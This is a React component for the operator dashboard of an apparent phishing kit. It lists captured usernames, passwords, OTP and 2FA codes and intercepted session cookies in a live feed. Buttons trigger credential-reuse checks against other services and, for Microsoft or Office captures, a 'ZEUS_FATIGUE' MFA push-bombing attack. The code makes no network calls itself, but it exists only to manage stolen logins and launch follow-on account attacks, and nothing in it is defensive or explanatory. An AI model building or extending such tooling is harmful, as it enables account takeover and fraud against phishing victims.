import React from 'react';

/**
 * HarvesterDashboard V2.0: Cyber-Matrix Edition
 * Provides high-fidelity, categorized visualization of captured data.
 */
function HarvesterDashboard({ credentials, cerberusResults, onCheckReuse, zeusAttacks, onLaunchZeus, onStopZeus }) {

    const renderField = (label, value, type = 'default') => {
        const colors = {
            login: '#00d2ff',
            mfa: '#ff9f00',
            session: '#00ff9d',
            default: '#ffbd2e'
        };
        const color = colors[type] || colors.default;

        return (
            <div key={label} style={{ display: 'flex', alignItems: 'center', marginBottom: '6px' }}>
                <span style={{
                    color: color,
                    fontWeight: 'bold',
                    fontSize: '0.7rem',
                    width: '80px',
                    textTransform: 'uppercase',
                    letterSpacing: '1px'
                }}>
                    {label}:
                </span>
                <span style={{ color: '#fff', fontSize: '0.85rem', fontFamily: 'monospace', textShadow: `0 0 5px ${color}44` }}>
                    {value}
                </span>
            </div>
        );
    };

    const getGroupType = (label) => {
        const lower = label.toLowerCase();
        if (lower.includes('otp') || lower.includes('2fa') || lower.includes('pin') || lower.includes('code') || lower.includes('security')) return 'mfa';
        if (lower.includes('user') || lower.includes('pass') || lower.includes('id') || lower.includes('email') || lower.includes('login')) return 'login';
        if (lower.includes('session') || lower.includes('cookie') || lower.includes('token')) return 'session';
        return 'default';
    };

    return (
        <div className="cyber-card" style={{ display: 'flex', flexDirection: 'column', height: '100%', background: '#050505' }}>
            {/* HUB HEADER */}
            <div style={{
                borderBottom: '1px solid #1a1a1a',
                padding: '12px 20px',
                display: 'flex',
                alignItems: 'center',
                justifyContent: 'space-between',
                background: 'linear-gradient(90deg, #0a0a0a, #050505)'
            }}>
                <div style={{ display: 'flex', alignItems: 'center', gap: '12px' }}>
                    <i className="fas fa-skull-crossbones" style={{ color: '#ff3333', fontSize: '1.2rem' }}></i>
                    <h3 style={{ margin: 0, fontSize: '0.9rem', fontWeight: '800', letterSpacing: '2px', color: '#eee' }}>
                        LIVE_HARVEST_FEED
                    </h3>
                </div>
                <div style={{ display: 'flex', gap: '8px', alignItems: 'center' }}>
                    <div className="pulse-dot" style={{ width: '8px', height: '8px', borderRadius: '50%', background: '#00ff9d', boxShadow: '0 0 10px #00ff9d' }}></div>
                    <span style={{ color: '#666', fontSize: '0.7rem', fontWeight: 'bold' }}>ACTIVE_MONITORING</span>
                    <span style={{
                        background: 'rgba(255, 189, 46, 0.1)',
                        color: '#ffbd2e',
                        padding: '2px 12px',
                        borderRadius: '20px',
                        fontSize: '0.75rem',
                        fontWeight: 'bold',
                        border: '1px solid rgba(255, 189, 46, 0.3)'
                    }}>
                        {credentials.length} CAPTURES
                    </span>
                </div>
            </div>

            {/* FEED CONTAINER */}
            <div style={{ flex: 1, overflowY: 'auto', padding: '15px' }}>
                {credentials.length === 0 ? (
                    <div style={{ textAlign: 'center', padding: '80px 20px', color: '#222' }}>
                        <i className="fas fa-satellite-dish" style={{ fontSize: '4rem', marginBottom: '20px', opacity: 0.1 }}></i>
                        <p style={{ fontSize: '0.8rem', fontWeight: 'bold', letterSpacing: '2px', color: '#333' }}>AWAITING_INCOMING_TRANSMISSION...</p>
                    </div>
                ) : (
                    credentials.map((cred, i) => {
                        const sessId = cred.session_id || `ID_${i}`;
                        const isSession = cred.type === 'session';
                        const sourceLabel = cred.source || 'UNKNOWN_ORIGIN';

                        return (
                            <div key={i} style={{
                                background: '#0a0a0a',
                                border: '1px solid #1a1a1a',
                                borderRadius: '4px',
                                marginBottom: '15px',
                                overflow: 'hidden',
                                transition: 'all 0.3s ease',
                                boxShadow: '0 4px 15px rgba(0,0,0,0.5)'
                            }}>
                                {/* CARD HEADER */}
                                <div style={{
                                    background: '#111',
                                    padding: '8px 15px',
                                    display: 'flex',
                                    justifyContent: 'space-between',
                                    alignItems: 'center',
                                    borderBottom: '1px solid #1a1a1a'
                                }}>
                                    <div style={{ display: 'flex', alignItems: 'center', gap: '10px' }}>
                                        <div style={{
                                            background: '#ffbd2e',
                                            color: '#000',
                                            fontSize: '0.6rem',
                                            fontWeight: '900',
                                            padding: '2px 8px',
                                            borderRadius: '2px'
                                        }}>
                                            {sourceLabel.replace('ap-', '').toUpperCase()}
                                        </div>
                                        <span style={{ color: '#555', fontSize: '0.65rem', fontWeight: 'bold', fontFamily: 'monospace' }}>
                                            SESS_ID: {sessId.substring(0, 12)}
                                        </span>
                                    </div>
                                    <span style={{ color: '#444', fontSize: '0.65rem', fontWeight: 'bold' }}>
                                        {new Date(cred.timestamp).toLocaleTimeString()}
                                    </span>
                                </div>

                                {/* CARD BODY */}
                                <div style={{ padding: '15px', position: 'relative' }}>
                                    {/* Data Sections */}
                                    {cred.fields && Object.keys(cred.fields).length > 0 ? (
                                        <div style={{ display: 'flex', flexDirection: 'column' }}>
                                            {Object.entries(cred.fields).map(([k, v]) => renderField(k, v, getGroupType(k)))}
                                        </div>
                                    ) : (
                                        <div style={{ display: 'flex', flexDirection: 'column' }}>
                                            {cred.username && renderField('User', cred.username, 'login')}
                                            {cred.password && renderField('Pass', cred.password, 'login')}
                                        </div>
                                    )}

                                    {/* Session/Data Section */}
                                    {cred.data && (
                                        <div style={{
                                            marginTop: '10px',
                                            background: 'rgba(0, 255, 157, 0.05)',
                                            padding: '8px',
                                            borderRadius: '4px',
                                            borderLeft: '2px solid #00ff9d'
                                        }}>
                                            <div style={{ color: '#00ff9d', fontSize: '0.7rem', fontWeight: 'bold', marginBottom: '5px' }}>
                                                <i className="fas fa-cookie-bite" style={{ marginRight: '5px' }}></i> SESSION_INTERCEPT
                                            </div>
                                            <div style={{ color: '#888', fontSize: '0.75rem', fontStyle: 'italic' }}>{cred.data}</div>
                                        </div>
                                    )}

                                    {/* ACTIONS OVERLAY (Bottom Right) */}
                                    <div style={{
                                        position: 'absolute',
                                        bottom: '10px',
                                        right: '10px',
                                        display: 'flex',
                                        gap: '8px'
                                    }}>
                                        {cred.type === 'credential' && (
                                            <>
                                                {!cerberusResults[i] ? (
                                                    <button onClick={() => onCheckReuse(cred, i)} className="cyber-btn-mini" style={{ color: '#00d2ff', borderColor: '#00d2ff88' }}>
                                                        VERIFY_REUSE
                                                    </button>
                                                ) : cerberusResults[i].status === 'checking' ? (
                                                    <div style={{ fontSize: '0.6rem', color: '#666' }}>REUSE_SCANNING...</div>
                                                ) : null}

                                                {/* Zeus Trigger if MSFT */}
                                                {(sourceLabel.includes('office') || sourceLabel.includes('microsoft')) && (
                                                    <button
                                                        onClick={() => zeusAttacks[i]?.status === 'running' ? onStopZeus(i) : onLaunchZeus(cred, i)}
                                                        style={{
                                                            background: 'none',
                                                            border: '1px solid #ff3333',
                                                            color: '#ff3333',
                                                            fontSize: '0.65rem',
                                                            padding: '2px 8px',
                                                            cursor: 'pointer',
                                                            borderRadius: '2px',
                                                            fontWeight: 'bold'
                                                        }}
                                                    >
                                                        {zeusAttacks[i]?.status === 'running' ? 'STOP_ZEUS' : 'ZEUS_FATIGUE ⚡'}
                                                    </button>
                                                )}
                                            </>
                                        )}
                                    </div>
                                </div>

                                {/* Cerberus Results Banner */}
                                {cerberusResults[i] && cerberusResults[i].status !== 'checking' && (
                                    <div style={{ padding: '5px 15px', background: '#111', borderTop: '1px solid #1a1a1a', display: 'flex', gap: '10px', flexWrap: 'wrap' }}>
                                        {Object.entries(cerberusResults[i]).map(([target, status]) => (
                                            <div key={target} style={{ fontSize: '0.6rem', fontWeight: 'bold' }}>
                                                <span style={{ color: '#666' }}>{target}:</span>
                                                <span style={{ color: status.includes('VALID') ? '#00ff9d' : '#ff3333', marginLeft: '5px' }}>{status}</span>
                                            </div>
                                        ))}
                                    </div>
                                )}
                            </div>
                        );
                    })
                )}
            </div>

            <style>{`
                .cyber-btn-mini {
                    background: transparent;
                    border: 1px solid;
                    font-size: 0.65rem;
                    padding: 2px 8px;
                    border-radius: 2px;
                    cursor: pointer;
                    font-weight: bold;
                    transition: all 0.2s;
                    text-transform: uppercase;
                }
                .cyber-btn-mini:hover {
                    background: rgba(255,255,255,0.05);
                }
                .pulse-dot {
                    animation: pulse 2s infinite;
                }
                @keyframes pulse {
                    0% { opacity: 1; transform: scale(1); }
                    50% { opacity: 0.5; transform: scale(1.2); }
                    100% { opacity: 1; transform: scale(1); }
                }
            `}</style>
        </div>
    );
}

export default HarvesterDashboard;
